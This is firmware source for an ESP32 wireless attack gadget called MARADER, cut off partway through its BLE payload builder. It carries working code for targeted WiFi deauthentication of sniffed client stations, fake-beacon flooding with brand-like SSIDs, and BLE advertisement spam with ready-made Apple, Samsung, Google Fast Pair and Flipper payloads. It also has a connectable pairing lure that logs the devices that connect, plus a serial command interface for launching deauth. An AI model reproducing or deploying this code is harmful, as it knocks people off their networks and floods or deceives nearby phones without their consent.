/*
 * MARADER v1.8 — Radio reconnaissance tool
 *
 * Hardware: ESP32 WROOM32 + ST7735S 80x160 + EC11 encoder + CC1101 433MHz
 *
 * v1.8: Deauth-фича (скан → выбор точки → sniffing станций → directed deauth),
 *       beacon count: кратно 5, min 5, max 40 (5,10,15,20,25,30,35,40).
 *
 * v1.3: WiFi submenus with settings, real AP creation,
 *       beacon list (verified APIs: esp_wifi_80211_tx, esp_wifi_set_channel)
 *
 * VERIFIED API (core 2.0.17, esp_wifi.h):
 *   - esp_wifi_80211_tx(ifx, buf, len, en_sys_seq)  line 1021
 *   - esp_wifi_set_channel(primary, second)          line 615
 *   - esp_wifi_set_promiscuous / rx_cb / filter
 *
 * Encoder: quadrature -> attachFullQuad + getCount()/4
 * Display: TFT_eSPI + TFT_eSprite (NO U8g2)
 */

#include <TFT_eSPI.h>
#include <SPI.h>
#include <ESP32Encoder.h>
#include <WiFi.h>
#include <esp_wifi.h>
#include <NimBLEDevice.h>

// === Display ===
TFT_eSPI tft = TFT_eSPI();
TFT_eSprite spr = TFT_eSprite(&tft);

// === Encoder ===
#define ENC_CLK   32
#define ENC_DT    33
#define ENC_SW    25
ESP32Encoder encoder;
long encRaw = 0;
int  encStep = 0;

// === Button ===
bool btnPrev = HIGH;
unsigned long btnDownAt = 0;
bool btnLongFired = false;

// === Main menu ===
const char* MENU[] = {
  "WiFi Scan",
  "Beacon Spam",
  "Deauth",
  "Create AP",
  "BLE",
  "RF Spectrum",
  "RF Play Freq",
  "RF Record"
};
const int MENU_COUNT = 8;
int menuIdx = 0;

// === Screens ===
enum Screen { SCR_MENU,
              SCR_WIFI_SCAN, SCR_BEACON_MENU, SCR_BEACON_RUN,
              SCR_AP_MENU,   SCR_AP_RUN,
              SCR_DEAUTH_SCAN, SCR_DEAUTH_STATIONS, SCR_DEAUTH_RUN,
              SCR_BLE_MENU, SCR_BLE_SCAN, SCR_BLE_SPAM_MENU, SCR_BLE_SPAM_RUN };
Screen curScreen = SCR_MENU;

// === Generic sub-level state ===
// subItems[] — строки подуровня; subSel — выделение; subValues[] — значения настроек
const char** subItems = nullptr;
int subCount = 0;
int subSel = 0;
int subValues[8] = {0};       // значения настраиваемых пунктов (канал, count...)
const char* subValueLabels[8] = {nullptr};  // если != nullptr — пункт принимает значение

// === Beacon settings ===
char beaconSSID[33] = "MARADER-GUEST";
int  beaconChannel = 6;
// Количество фейковых точек: кратно 5, минимум 5, максимум 40
// (шаг 5: 5,10,15,20,25,30,35,40)
#define BEACON_MIN   5
#define BEACON_MAX   40
#define BEACON_STEP  5
int  beaconCount = 10;
int  beaconInterval = 5;      // задержка между beacon'ами (мс)
int  beaconPower = 85;        // TX power (dBm, 0-85)

// === Deauth state ===
#define DEAUTH_MAX_STATIONS 8
struct Station {
  uint8_t mac[6];
  bool valid;
  char lastSeen[20];   // строка "SSID" для лога
  char name[16];       // имя устройства (по OUI)
};
Station deauthStations[DEAUTH_MAX_STATIONS];
int deauthStationCount = 0;
uint8_t deauthTargetBssid[6];
uint8_t deauthTargetChannel = 0;
bool deauthRunning = false;
unsigned long deauthLastPacket = 0;
unsigned long deauthStartTime = 0;
int deauthPacketCount = 0;
int deauthLastErr = 0;   // код последней ошибки TX (0 = OK)
bool snifferEnabled = false;
// Навигация по списку станций
int deauthSelectedStation = 0;
int deauthStationScroll = 0;
int deauthTargetNetIdx = 0;   // индекс сети, для которой открыт список станций

#define DEAUTH_PERIOD_MS 50   // период отправки deauth пакета

// === AP settings ===
char apSSID[33] = "MARADER-AP";
char apPass[64] = "marader12345";   // WPA2, минимум 8 символов
// 1 удалён, WiFi сам выбирает
bool apRunning = false;

// === BLE state ===
#define BLE_MAX_DEVICES 32
struct MARADERBLEDevice {
  char mac[18];           // "AA:BB:CC:DD:EE:FF"
  uint8_t payload[64];    // advertising payload
  uint8_t payloadSize;
  int8_t rssi;
  uint32_t lastSeen;
  bool valid;
};
MARADERBLEDevice bleDevices[BLE_MAX_DEVICES];
int bleDeviceCount = 0;
int bleSelectedDevice = 0;
int bleDeviceScroll = 0;

// BLE Scan settings
int bleScanDuration = 10;    // секунд (5/10/30)
bool bleScanActive = false;

// BLE Spam settings
int bleSpamType = 0;         // 0=Apple, 1=Samsung, 2=Google, 3=Flipper, 4=BT Names, 5=All, 6=GATT Pair (connectable+log)
int bleSpamInterval = 100;   // мс (50/100/200/500)
bool bleSpamRunning = false;
unsigned long bleSpamLastPacket = 0;
int bleSpamPacketCount = 0;
// GATT Pair mode: логирование подключений
int bleConnectCount = 0;
unsigned long bleLastConnect = 0;

// NimBLE объекты
NimBLEScan* pBLEScan = nullptr;
NimBLEServer* pBLEServer = nullptr;
NimBLEAdvertising* pBLEAdv = nullptr;
bool bleInitialized = false;


// === Random SSID generator: бытовой словарь ===
const char* SSID_PREFIX[] = {
  "HOME", "WiFi", "Network", "Internet", "Connect", "Link", "Net", "Access",
  "Guest", "Office", "Lab", "Studio", "Cafe", "Shop", "Hotel", "Apartment"
};
const char* SSID_SUFFIX[] = {
  "5G", "2.4G", "Main", "Backup", "Extended", "Primary", "Secondary",
  "Network", "Router", "AP", "Hotspot", "Point", "Station", "Hub"
};
const char* SSID_TECH[] = {
  "ASUS", "TP-Link", "D-Link", "Linksys", "Netgear", "ZTE", "Huawei",
  "Tenda", "Xiaomi", "Keenetic", "Edimax", "Belkin", "Buffalo"
};

String generateRandomSSID() {
  randomSeed(esp_random());  // hardware RNG
  int type = random(3);
  String ssid;
  
  if (type == 0) {
    // PREFIX + SUFFIX
    ssid = String(SSID_PREFIX[random(16)]) + SSID_SUFFIX[random(14)];
  } else if (type == 1) {
    // TECH + number
    ssid = String(SSID_TECH[random(13)]) + "-" + String(random(100, 999));
  } else {
    // PREFIX + tech + number
    ssid = String(SSID_PREFIX[random(16)]) + SSID_TECH[random(13)] + String(random(10, 99));
  }
  
  return ssid;
}

String generateRandomPassword(int len) {
  const char charset[] = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789!@#$%^&*";
  String pass;
  randomSeed(esp_random() + micros());
  for (int i = 0; i < len; i++) {
    pass += charset[random(sizeof(charset) - 1)];
  }
  return pass;
}

int wifiScrollOffset = 0;
int wifiSelected = 0;
// === WiFi scan state ===
char apSSIDBuf[20][33];
int  apRSSI[20];
int  apChannel[20];      // каналы найденных сетей (для deauth)
int  apCount = 0;
bool scanInProgress = false;
unsigned long scanStart = 0;
bool deauthScanMode = false;   // true если скан запущен из меню Deauth

// ============================ SETUP ============================
void setup() {
  Serial.begin(115200);
  delay(500);
  Serial.println("\n=== MARADER v1.3 ===");

  tft.init();
  tft.setRotation(3);
  tft.fillScreen(TFT_BLACK);
  spr.createSprite(160, 80);

  spr.fillSprite(TFT_BLACK);
  spr.setTextColor(TFT_CYAN, TFT_BLACK);
  spr.drawString("MARADER", 40, 25, 2);
  spr.setTextColor(TFT_WHITE, TFT_BLACK);
  spr.drawString("v1.3", 62, 45, 2);
  spr.pushSprite(0, 0);
  delay(800);

  pinMode(ENC_SW, INPUT_PULLUP);
  encoder.attachFullQuad(ENC_CLK, ENC_DT);
  encoder.setCount(0);
  Serial.printf("Encoder: CLK=%d DT=%d SW=%d\n", ENC_CLK, ENC_DT, ENC_SW);

  WiFi.mode(WIFI_OFF);
  randomSeed(esp_random());  // для рандомных BSSID
  drawMenu();
  Serial.println("Ready");
}

// ============================ LOOP ============================
void loop() {
  long newRaw = encoder.getCount();
  if (newRaw != encRaw) { encRaw = newRaw; encStep = encRaw / 4; }

  // --- Button: long press проверяется КАЖДЫЙ цикл пока нажата ---
  bool btnNow = digitalRead(ENC_SW);
  unsigned long now = millis();
  if (btnNow == LOW) {
    if (btnPrev == HIGH) { btnDownAt = now; btnLongFired = false; }
    else if (!btnLongFired && now - btnDownAt > 700) {
      btnLongFired = true;
      onBack();
    }
  } else {
    if (btnPrev == LOW && !btnLongFired) onSelect();
  }
  btnPrev = btnNow;

  // --- Dispatch ---
  switch (curScreen) {
    case SCR_MENU:        handleMenuNav(); break;
    case SCR_WIFI_SCAN:   
      if (scanInProgress) handleWifiScan();
      else handleWifiNav();  // навигация по результатам
      break;
    case SCR_DEAUTH_SCAN:
      if (scanInProgress) handleWifiScan();
      else handleWifiNav();
      break;
    case SCR_DEAUTH_STATIONS:
      handleStationNav();
      tickStationScreen();   // автообновление при появлении станций
      break;
    case SCR_BEACON_MENU:
    case SCR_AP_MENU:     handleSubNav(); break;
    case SCR_BEACON_RUN:
    case SCR_AP_RUN:      break;
    case SCR_DEAUTH_RUN:  tickDeauth(); break;
    case SCR_BLE_MENU:    handleBLEMenuNav(); break;
    case SCR_BLE_SCAN:    handleBLEScanNav(); break;
    case SCR_BLE_SPAM_MENU: handleBLESpamMenuNav(); break;
    case SCR_BLE_SPAM_RUN:  tickBLESpam(); break;
  }

  // --- Serial CLI для отладки/автономного управления (только в debug-сборках) ---
  #ifdef SERIAL_CLI
  if (Serial.available()) {
    String cmd = Serial.readStringUntil('\n');
    cmd.trim();
    if (cmd.length() == 0) return;
    
    Serial.printf("[CLI] cmd=%s screen=%d\n", cmd.c_str(), curScreen);
    
    // dscan — начать deauth scan
    if (cmd == "dscan") {
      startDeauthScan();
    }
    // dstat <idx> — показать список станций для сети idx
    else if (cmd.startsWith("dstat ")) {
      int idx = cmd.substring(5).toInt();
      if (idx >= 0 && idx < apCount) openStationList(idx);
    }
    // deauth <staIdx> — запустить deauth на станцию staIdx
    else if (cmd.startsWith("deauth ")) {
      int staIdx = cmd.substring(7).toInt();
      startDeauthOnStation(staIdx);
    }
    // stop — остановить всё
    else if (cmd == "stop") {
      if (deauthRunning) stopDeauth();
      if (bleSpamRunning) stopBLESpam();
      if (apRunning) { WiFi.softAPdisconnect(true); apRunning = false; }
      curScreen = SCR_MENU;
      drawMenu();
    }
    // blepair — запустить GATT Pair spam (type 6)
    else if (cmd == "blepair") {
      startBLESpam(6);
    }
    // blesc / blescan — BLE scan
    else if (cmd == "blescan" || cmd == "blesc") {
      startBLEScan();
    }
    // status — показать текущее состояние
    else if (cmd == "status") {
      Serial.printf("screen=%d deauthRun=%d packets=%d err=%d\n", 
                    curScreen, deauthRunning, deauthPacketCount, deauthLastErr);
      Serial.printf("bleSpamRun=%d type=%d packets=%d connects=%d\n",
                    bleSpamRunning, bleSpamType, bleSpamPacketCount, bleConnectCount);
      Serial.printf("apCount=%d stationCount=%d\n", apCount, deauthStationCount);
    }
    else {
      Serial.println("[CLI] unknown cmd. Available: dscan, dstat <idx>, deauth <idx>, stop, blepair, blesc/blescan, status");
    }
  }
  #endif

  delay(10);
}

// ============================ GENERIC LIST UI ====================
// Рисует список строк с прокруткой. rowsTotal — всего строк (включая заголовок).
// Выделяемый индекс — hl (или -1 если нет выделения).
void drawList(const char* title, const char** items, int count, int hl,
              const char* hint, int scrollOffset) {
  spr.fillSprite(TFT_BLACK);
  spr.setTextColor(TFT_CYAN, TFT_BLACK);
  spr.drawString(title, 2, 2, 1);

  const int TOP = 14, STEP = 10, VISIBLE = 6;

  for (int i = 0; i < VISIBLE; i++) {
    int idx = scrollOffset + i;
    if (idx >= count) break;
    int y = TOP + i * STEP;
    if (idx == hl) {
      spr.fillRect(0, y - 1, 160, 10, TFT_WHITE);
      spr.setTextColor(TFT_BLACK, TFT_WHITE);
    } else {
      spr.setTextColor(TFT_WHITE, TFT_BLACK);
    }
    spr.drawString(items[idx], 4, y, 1);
  }

  // Индикатор прокрутки
  if (count > VISIBLE) {
    spr.setTextColor(TFT_DARKGREY, TFT_BLACK);
    char info[12];
    sprintf(info, "%d/%d", hl + 1, count);
    spr.drawString(info, 128, 2, 1);
  }

  if (hint) {
    spr.setTextColor(TFT_DARKGREY, TFT_BLACK);
    spr.drawString(hint, 4, 72, 1);
  }
  spr.pushSprite(0, 0);
}

// Вычисляет offset прокрутки так, чтобы hl всегда был виден
int calcScroll(int hl, int count) {
  const int VISIBLE = 6;
  if (count <= VISIBLE) return 0;
  if (hl < VISIBLE - 1) return 0;
  if (hl > count - VISIBLE) return count - VISIBLE;
  return hl - (VISIBLE - 1) / 2;
}

// ============================ MAIN MENU ============================
void drawMenu() {
  static const char* hint = "OK=sel  BACK";
  drawList("MARADER", MENU, MENU_COUNT, menuIdx, hint, calcScroll(menuIdx, MENU_COUNT));
}

// Сброс состояния энкодера при смене экрана (иначе lastStep в обработчиках
// "догоняет" старое значение и выбор сдвигается при возврате)
static int lastMenuStep = 0;
static int lastWifiStep = 0;
static int lastStationStep = 0;

void resetEncoderState() {
  lastMenuStep = encStep;
  lastWifiStep = encStep;
  lastStationStep = encStep;
}

void handleMenuNav() {
  if (encStep != lastMenuStep) {
    int delta = encStep - lastMenuStep;
    lastMenuStep = encStep;
    menuIdx = constrain(menuIdx + delta, 0, MENU_COUNT - 1);
    drawMenu();
  }
}

// BLE menu navigation
void handleBLEMenuNav() {
  static int lastStep = 0;
  if (encStep != lastStep) {
    int delta = encStep - lastStep;
    lastStep = encStep;
    // BLE menu has 2 items: Scan, Spam
    static int bleMenuIdx = 0;
    bleMenuIdx = constrain(bleMenuIdx + delta, 0, 1);
    
    static const char* bleItems[] = {"BLE Scan", "BLE Spam"};
    static const char* hint = "OK=sel  BACK";
    drawList("BLE", bleItems, 2, bleMenuIdx, hint, 0);
    
    // Сохраняем для onSelect
    static int* ptr = &bleMenuIdx;
    // HACK: используем глобальную переменную для передачи в onSelect
    extern int bleMenuSelection;
    bleMenuSelection = bleMenuIdx;
  }
}

int bleMenuSelection = 0;

// BLE Spam type menu navigation
void handleBLESpamMenuNav() {
  static int lastStep = 0;
  if (encStep != lastStep) {
    int delta = encStep - lastStep;
    lastStep = encStep;
    bleSpamType = constrain(bleSpamType + delta, 0, 6);
    
    static const char* spamItems[] = {"Apple", "Samsung", "Google", "Flipper", "BT Names", "All", "GATT Pair"};
    static const char* hint = "OK=start  BACK";
    drawList("BLE Spam Type", spamItems, 7, bleSpamType, hint, 0);
  }
}

// ============================ SELECT / BACK ============================
void onSelect() {
  Serial.printf("Select screen=%d idx=%d\n", curScreen, menuIdx);
  switch (curScreen) {
    case SCR_MENU:
      switch (menuIdx) {
        case 0: startWifiScan(); break;
        case 1: openBeaconMenu(); break;
        case 2: startDeauthScan(); break;
        case 3: openApMenu(); break;
        case 4: openBLEMenu(); break;
        default: showTodo(); break;
      }
      break;
    case SCR_BEACON_MENU:
      if (subSel == 0) startBeaconSpam();     // START
      else if (subSel == 1) editBeaconCount();
      else if (subSel == 2) editBeaconInterval();
      else if (subSel == 3) editBeaconPower();
      break;
    case SCR_AP_MENU:
      if (subSel == 0) startCreateAP();       // START
      else if (subSel == 1) editApSSID();
      else if (subSel == 2) editApPass();
      else if (subSel == 3) showApIP();       // показать IP
      else if (subSel == 4) genApPassword();  // сгенерировать пароль
      break;
    case SCR_WIFI_SCAN:
      // Открыть выбранную точку → в режиме Deauth переходим к sniffing
      if (scanInProgress) break;
      if (menuIdx == 0) {
        // из обычного WiFi Scan — OK ничего не делает (просмотр)
      }
      break;
    case SCR_DEAUTH_SCAN:
      // OK на точке = начать sniffing и показать устройства
      if (!scanInProgress) openStationList(wifiSelected);
      break;
    case SCR_DEAUTH_STATIONS:
      // OK на устройстве = запустить deauth на него
      if (!scanInProgress) startDeauthOnStation(deauthSelectedStation);
      break;
    case SCR_BLE_MENU:
      if (bleMenuSelection == 0) {
        startBLEScan();
      } else {
        openBLESpamMenu();
      }
      break;
    case SCR_BLE_SPAM_MENU:
      startBLESpam(bleSpamType);
      break;
    default: break;
  }
}

void onBack() {
  Serial.println("Back");
  // Останавливаем фоновые процессы
  if (scanInProgress) { WiFi.scanDelete(); scanInProgress = false; }
  if (apRunning) { WiFi.softAPdisconnect(true); apRunning = false; Serial.println("AP stopped"); }
  if (deauthRunning) { stopDeauth(); }
  if (bleSpamRunning) { stopBLESpam(); }

  // Сброс состояния энкодера при смене экрана
  resetEncoderState();

  // BLE-потоки: BACK из SCR_BLE_SPAM_RUN → SCR_BLE_SPAM_MENU → SCR_BLE_MENU → SCR_MENU
  if (curScreen == SCR_BLE_SPAM_RUN) {
    curScreen = SCR_BLE_SPAM_MENU;
    openBLESpamMenu();
    return;
  }
  if (curScreen == SCR_BLE_SPAM_MENU) {
    curScreen = SCR_BLE_MENU;
    openBLEMenu();
    return;
  }
  if (curScreen == SCR_BLE_SCAN) {
    if (bleScanActive && pBLEScan) {
      pBLEScan->stop();
      bleScanActive = false;
    }
    curScreen = SCR_BLE_MENU;
    openBLEMenu();
    return;
  }
  if (curScreen == SCR_BLE_MENU) {
    curScreen = SCR_MENU;
    drawMenu();
    return;
  }

  // Deauth-потоки: BACK из SCR_DEAUTH_RUN → SCR_DEAUTH_STATIONS → SCR_DEAUTH_SCAN → SCR_MENU
  if (curScreen == SCR_DEAUTH_RUN) {
    curScreen = SCR_DEAUTH_STATIONS;
    drawStationList();
    return;
  }
  if (curScreen == SCR_DEAUTH_STATIONS) {
    curScreen = SCR_DEAUTH_SCAN;
    drawWifiResults();
    return;
  }

  curScreen = SCR_MENU;
  drawMenu();
}

void showTodo() {
  curScreen = SCR_BEACON_MENU;   // используем generic экран
  subCount = 1; subSel = 0;
  static const char* todoItem[] = {"Coming soon..."};
  subItems = todoItem;
  drawSub();
}

// ============================ SUBMENU FRAMEWORK ============================
const char* BEACON_ITEMS[]  = {"START", "Count:", "Interval (ms):", "Power:"};
const char* AP_ITEMS[]      = {"START", "SSID:", "Password:", "IP:", "GenPass"};

void enterSub(const char** items, int count) {
  subItems = items;
  subCount = count;
  subSel = 0;
}

void drawSub() {
  // Формируем строки с текущими значениями
  static char lines[8][33];
  const char** display = subItems;   // упрощённо: рисуем как есть + значение
  // Копим строки для отображения
  static const char* out[8];
  for (int i = 0; i < subCount; i++) {
    out[i] = subItems[i];
  }
  // Значения дорисовываем отдельным вызовом (проще: суффикс в строке)
  // Для краткости — рисуем список, значения показываем справа
  int scroll = calcScroll(subSel, subCount);
  spr.fillSprite(TFT_BLACK);
  const char* title = (curScreen == SCR_BEACON_MENU) ? "Beacon Spam" : "Create AP";
  spr.setTextColor(TFT_CYAN, TFT_BLACK);
  spr.drawString(title, 2, 2, 1);

  const int TOP = 14, STEP = 10, VISIBLE = 6;
  for (int i = 0; i < VISIBLE; i++) {
    int idx = scroll + i;
    if (idx >= subCount) break;
    int y = TOP + i * STEP;
    if (idx == subSel) {
      spr.fillRect(0, y - 1, 160, 10, TFT_WHITE);
      spr.setTextColor(TFT_BLACK, TFT_WHITE);
    } else {
      spr.setTextColor(TFT_WHITE, TFT_BLACK);
    }

    // Строка + значение справа
    String line = String(out[idx]);
    if (curScreen == SCR_BEACON_MENU) {
      if (idx == 1) line = String("Count: ") + beaconCount;
      if (idx == 2) line = String("Interval: ") + beaconInterval + " ms";
      if (idx == 3) line = String("Power: ") + beaconPower + " dBm";
    } else {
      if (idx == 1) line = String("SSID: ") + apSSID;
      if (idx == 2) line = String("Pass: ") + apPass;
      if (idx == 3) line = "IP: (show)";
      if (idx == 4) line = "GenPass (random)";
    }
    // Обрезаем по ширине 150px
    char buf[40];
    line.toCharArray(buf, sizeof buf);
    while (spr.textWidth(buf, 1) > 150 && strlen(buf) > 4) buf[strlen(buf) - 1] = 0;

    spr.drawString(buf, 4, y, 1);
  }

  spr.setTextColor(TFT_DARKGREY, TFT_BLACK);
  spr.drawString("OK=edit BACK", 4, 72, 1);
  spr.pushSprite(0, 0);
}

void handleSubNav() {
  static int lastStep = 0;
  if (encStep != lastStep) {
    int delta = encStep - lastStep;
    lastStep = encStep;
    subSel = constrain(subSel + delta, 0, subCount - 1);
    drawSub();
  }
}

void openBeaconMenu() {
  curScreen = SCR_BEACON_MENU;
  enterSub(BEACON_ITEMS, 4);
  drawSub();
}

// ============================ BLE ============================
// BLE инициализация
void startBLE() {
  if (bleInitialized) return;
  
  // Останавливаем WiFi перед инициализацией BLE
  WiFi.mode(WIFI_OFF);
  delay(100);
  
  Serial.println("Initializing BLE...");
  bool initResult = NimBLEDevice::init("");
  Serial.printf("NimBLEDevice::init() returned: %d\n", initResult);
  
  if (initResult) {
    bleInitialized = true;
    Serial.println("BLE initialized successfully");
  } else {
    Serial.println("BLE initialization FAILED");
  }
}

void stopBLE() {
  if (!bleInitialized) return;
  NimBLEDevice::deinit(true);
  bleInitialized = false;
  pBLEScan = nullptr;
  pBLEServer = nullptr;
  pBLEAdv = nullptr;
  Serial.println("BLE stopped");
}

// BLE Scan callback
class BLEScanCallbacks : public NimBLEScanCallbacks {
  void onResult(const NimBLEAdvertisedDevice* advertisedDevice) override {
    if (bleDeviceCount >= BLE_MAX_DEVICES) return;
    
    // Дедупликация по MAC
    String macStr = advertisedDevice->getAddress().toString().c_str();
    for (int i = 0; i < bleDeviceCount; i++) {
      if (strcmp(bleDevices[i].mac, macStr.c_str()) == 0) {
        // Обновляем существующее
        bleDevices[i].rssi = advertisedDevice->getRSSI();
        bleDevices[i].lastSeen = millis();
        return;
      }
    }
    
    // Новое устройство
    MARADERBLEDevice& dev = bleDevices[bleDeviceCount];
    strncpy(dev.mac, macStr.c_str(), sizeof(dev.mac) - 1);
    dev.mac[sizeof(dev.mac) - 1] = 0;
    dev.rssi = advertisedDevice->getRSSI();
    dev.lastSeen = millis();
    dev.valid = true;
    
    // Копируем payload
    const std::vector<uint8_t>& payload = advertisedDevice->getPayload();
    dev.payloadSize = min((size_t)sizeof(dev.payload), payload.size());
    memcpy(dev.payload, payload.data(), dev.payloadSize);
    
    bleDeviceCount++;
    Serial.printf("BLE found: %s RSSI=%d payload=%d\n", dev.mac, dev.rssi, dev.payloadSize);
  }
  
  void onScanEnd(const NimBLEScanResults& results, int reason) override {
    bleScanActive = false;
    Serial.printf("BLE scan complete: %d devices\n", results.getCount());
    drawBLEList();
  }
};

static BLEScanCallbacks bleScanCB;

// === GATT Pair mode: логирование подключений ===
// ВАЖНО: имя класса не BLEServerCallbacks — в NimBLEDevice.h есть #define BLEServerCallbacks NimBLEServerCallbacks
class MARADERServerCallbacks : public NimBLEServerCallbacks {
  void onConnect(NimBLEServer* pServer, NimBLEConnInfo& connInfo) override {
    bleConnectCount++;
    bleLastConnect = millis();
    Serial.printf("BLE CONNECT #%d from %s (handle=%d)\n",
                  bleConnectCount,
                  connInfo.getAddress().toString().c_str(),
                  connInfo.getConnHandle());
  }
  void onDisconnect(NimBLEServer* pServer, NimBLEConnInfo& connInfo, int reason) override {
    Serial.printf("BLE DISCONNECT reason=%d (total connects=%d)\n", reason, bleConnectCount);
    // Перезапускаем advertising после дисконнекта (как Marauder)
    if (bleSpamRunning && pBLEAdv) {
      pBLEAdv->start();
    }
  }
};
static MARADERServerCallbacks bleServerCB;

void startBLEScan() {
  startBLE();
  
  if (!pBLEScan) {
    pBLEScan = NimBLEDevice::getScan();
    pBLEScan->setScanCallbacks(&bleScanCB, false);
    pBLEScan->setActiveScan(true);
    pBLEScan->setInterval(100);
    pBLEScan->setWindow(99);
  }
  
  bleDeviceCount = 0;
  bleSelectedDevice = 0;
  bleDeviceScroll = 0;
  bleScanActive = true;
  
  curScreen = SCR_BLE_SCAN;
  drawBLEList();
  
  Serial.printf("BLE scan started (%d sec)\n", bleScanDuration);
  // NimBLE 2.x: длительность в МИЛИСЕКУНДАХ (в 1.x были секунды)
  pBLEScan->start((uint32_t)bleScanDuration * 1000, false);
}

void drawBLEList() {
  spr.fillSprite(TFT_BLACK);
  spr.setTextColor(TFT_CYAN, TFT_BLACK);
  
  if (bleScanActive) {
    spr.drawString("BLE Scan...", 2, 2, 1);
    spr.setTextColor(TFT_WHITE, TFT_BLACK);
    spr.drawString("Scanning...", 4, 20, 1);
  } else if (bleDeviceCount == 0) {
    spr.drawString("BLE Devices", 2, 2, 1);
    spr.setTextColor(TFT_WHITE, TFT_BLACK);
    spr.drawString("No devices found", 4, 20, 1);
  } else {
    spr.drawString("BLE Devices", 2, 2, 1);
    
    const int TOP = 14, STEP = 10, VISIBLE = 6;
    for (int i = 0; i < VISIBLE; i++) {
      int idx = bleDeviceScroll + i;
      if (idx >= bleDeviceCount) break;
      int y = TOP + i * STEP;
      
      if (idx == bleSelectedDevice) {
        spr.fillRect(0, y - 1, 160, 10, TFT_WHITE);
        spr.setTextColor(TFT_BLACK, TFT_WHITE);
      } else {
        spr.setTextColor(TFT_WHITE, TFT_BLACK);
      }
      
      // Формат: "MAC  RSSI"
      char line[32];
      snprintf(line, sizeof(line), "%s %d", bleDevices[idx].mac, bleDevices[idx].rssi);
      spr.drawString(line, 4, y, 1);
    }
    
    // Индикатор прокрутки
    if (bleDeviceCount > VISIBLE) {
      spr.setTextColor(TFT_DARKGREY, TFT_BLACK);
      char info[12];
      sprintf(info, "%d/%d", bleSelectedDevice + 1, bleDeviceCount);
      spr.drawString(info, 128, 2, 1);
    }
  }
  
  spr.setTextColor(TFT_DARKGREY, TFT_BLACK);
  spr.drawString("OK=spam BACK", 4, 72, 1);
  spr.pushSprite(0, 0);
}

void handleBLEScanNav() {
  if (bleScanActive || bleDeviceCount == 0) return;
  
  static int lastStep = 0;
  if (encStep != lastStep) {
    int delta = encStep - lastStep;
    lastStep = encStep;
    bleSelectedDevice = constrain(bleSelectedDevice + delta, 0, bleDeviceCount - 1);
    
    // Прокрутка
    const int VISIBLE = 6;
    if (bleSelectedDevice >= bleDeviceScroll + VISIBLE) {
      bleDeviceScroll = bleSelectedDevice - VISIBLE + 1;
    } else if (bleSelectedDevice < bleDeviceScroll) {
      bleDeviceScroll = bleSelectedDevice;
    }
    
    drawBLEList();
  }
}

// BLE Spam payload generators
NimBLEAdvertisementData getBLEPayload(int type) {
  NimBLEAdvertisementData advData;
  uint8_t raw[64];
  int i = 0;
  
  switch (type) {
    case 0: { // Apple
      if (random(10) > 0) {
        // Apple Action (11 байт)
        raw[i++] = 0x0A;
        raw[i++] = 0xFF;
        raw[i++] = 0x4C;
        raw[i++] = 0x00;
        raw[i++] = 0x0F;
        raw[i++] = 0x05;
        raw[i++] = 0xC0;
        const uint8_t types[] = {0x27, 0x09, 0x02, 0x1e, 0x2b, 0x2f, 0x01, 0x06, 0x20};
        raw[i++] = types[random(sizeof(types))];
        raw[i++] = random(256);
        raw[i++] = random(256);
        raw[i++] = random(256);
        advData.addData(raw, i);
      } else {
        // Apple Device (21 байт)
        raw[i++] = 0x14;
        raw[i++] = 0xFF;
        raw[i++] = 0x4C;
        raw[i++] = 0x00;
        raw[i++] = 0x07;
        raw[i++] = 0x0F;
        raw[i++] = 0x00;
        const uint16_t devTypes[] = {0x0220, 0x0F20, 0x1320, 0x1420, 0x0E20, 0x0A20, 0x0055, 0x0C20, 0x1120, 0x0520, 0x1020, 0x0920, 0x1720, 0x1220, 0x1620};
        uint16_t t = devTypes[random(sizeof(devTypes) / sizeof(devTypes[0]))];
        raw[i++] = (t >> 8) & 0xFF;
        raw[i++] = t & 0xFF;
        raw[i++] = 0xAC;
        raw[i++] = 0x90;
        raw[i++] = 0x85;
        raw[i++] = 0x75;
        raw[i++] = 0x94;
        raw[i++] = 0x65;
        raw[i++] = random(256);
        raw[i++] = random(256);
        raw[i++] = random(256);
        raw[i++] = random(256);
        raw[i++] = random(256);
        raw[i++] = 0x00;
        advData.addData(raw, i);
      }
      break;
    }
    
    case 1: { // Samsung (15 байт)
      const uint8_t models[] = {0x1A, 0x02, 0x03, 0x06, 0x07, 0x08, 0x09, 0x0B, 0x0C, 0x11, 0x12, 0x14, 0x15, 0x16, 0x17, 0x1B, 0x1C, 0x1D, 0x1E, 0x20};
      raw[i++] = 0x0E;
      raw[i++] = 0xFF;
      raw[i++] = 0x75;
      raw[i++] = 0x00;
      raw[i++] = 0x01;
      raw[i++] = 0x00;
      raw[i++] = 0x02;
      raw[i++] = 0x00;
      raw[i++] = 0x01;
      raw[i++] = 0x01;
      raw[i++] = 0xFF;
      raw[i++] = 0x00;
      raw[i++] = 0x00;
      raw[i++] = models[random(sizeof(models))];
      advData.addData(raw, i);
      break;
    }
    
    case 2: { // Google Fast Pair (14 байт)
      raw[i++] = 0x03;
      raw[i++] = 0x03;
      raw[i++] = 0x2C;
      raw[i++] = 0xFE;
      raw[i++] = 0x06;
      raw[i++] = 0x16;
      raw[i++] = 0x2C;
      raw[i++] = 0xFE;
      raw[i++] = 0x00;
      raw[i++] = 0xB7;
      raw[i++] = 0x27;
      raw[i++] = 0x02;
      raw[i++] = 0x0A;
      raw[i++] = (random(120) - 100) & 0xFF;  // -100 to +20 dBm
      advData.addData(raw, i);
      break;
    }
    
    case 3: { // Flipper Zero (31 байт) — точная копия эталона Marauder
      char Name[6];
      const char letters[] = "ABCDEFGHIJKLMNOPQRSTUVWXYZ";
      for (int j = 0; j < 5; j++) Name[j] = letters[random(26)];
      Name[5] = 0;
      raw[i++] = 0x02;  // Flags length
      raw[i++] = 0x01;  // Flags type
      raw[i++] = 0x06;  // Flags value
      raw[i++] = 0x06;  // Name length (5 + type)
      raw[i++] = 0x09;  // Complete Local Name type
      memcpy(&raw[i], Name, 5);
      i += 5;
      raw[i++] = 0x03;  // Incomplete List of 16-bit Service UUIDs length
      raw[i++] = 0x02;  // type
      raw[i++] = 0x80 + (random(3) + 1);  // Service UUID
      raw[i++] = 0x30;
      raw[i++] = 0x02;  // TX Power level length
      raw[i++] = 0x0A;  // TX Power level type
      raw[i++] = 0x00;  // TX Power level value
      raw[i++] = 0x05;  // Manufacturer Specific length
      raw[i++] = 0xFF;  // type
      raw[i++] = 0xBA;  // LSB of Manufacturer ID (Flipper Zero: 0x0FBA)
      raw[i++] = 0x0F;  // MSB
      raw[i++] = 0x4C;
      raw[i++] = 0x75;
      raw[i++] = 0x67;
      raw[i++] = 0x26;
      raw[i++] = 0xE1;
      raw[i++] = 0x80;
